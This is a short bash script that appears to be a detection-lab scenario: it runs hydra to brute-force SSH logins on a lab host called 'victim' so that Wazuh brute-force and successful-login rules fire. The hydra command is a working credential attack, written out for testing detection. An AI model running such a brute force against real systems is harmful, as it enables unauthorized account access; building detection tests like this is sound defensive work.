#!/usr/bin/env bash
# Scenario 2: SSH brute force against the victim with a wordlist that contains
# the correct password (line 25). hydra stops at the first hit -> a successful
# login after many failures. Lab network only. Expected: Wazuh rule 100120.
set -euo pipefail
# -t 1 (sequential) so the many failures clearly precede the success in the log
# stream; a fast parallel scan can let the success be processed before the
# brute-force correlation (5763) fires.
hydra -l "$LAB_SSH_USER" -P /attacks/wordlists/passwords.txt -t 1 -f ssh://victim
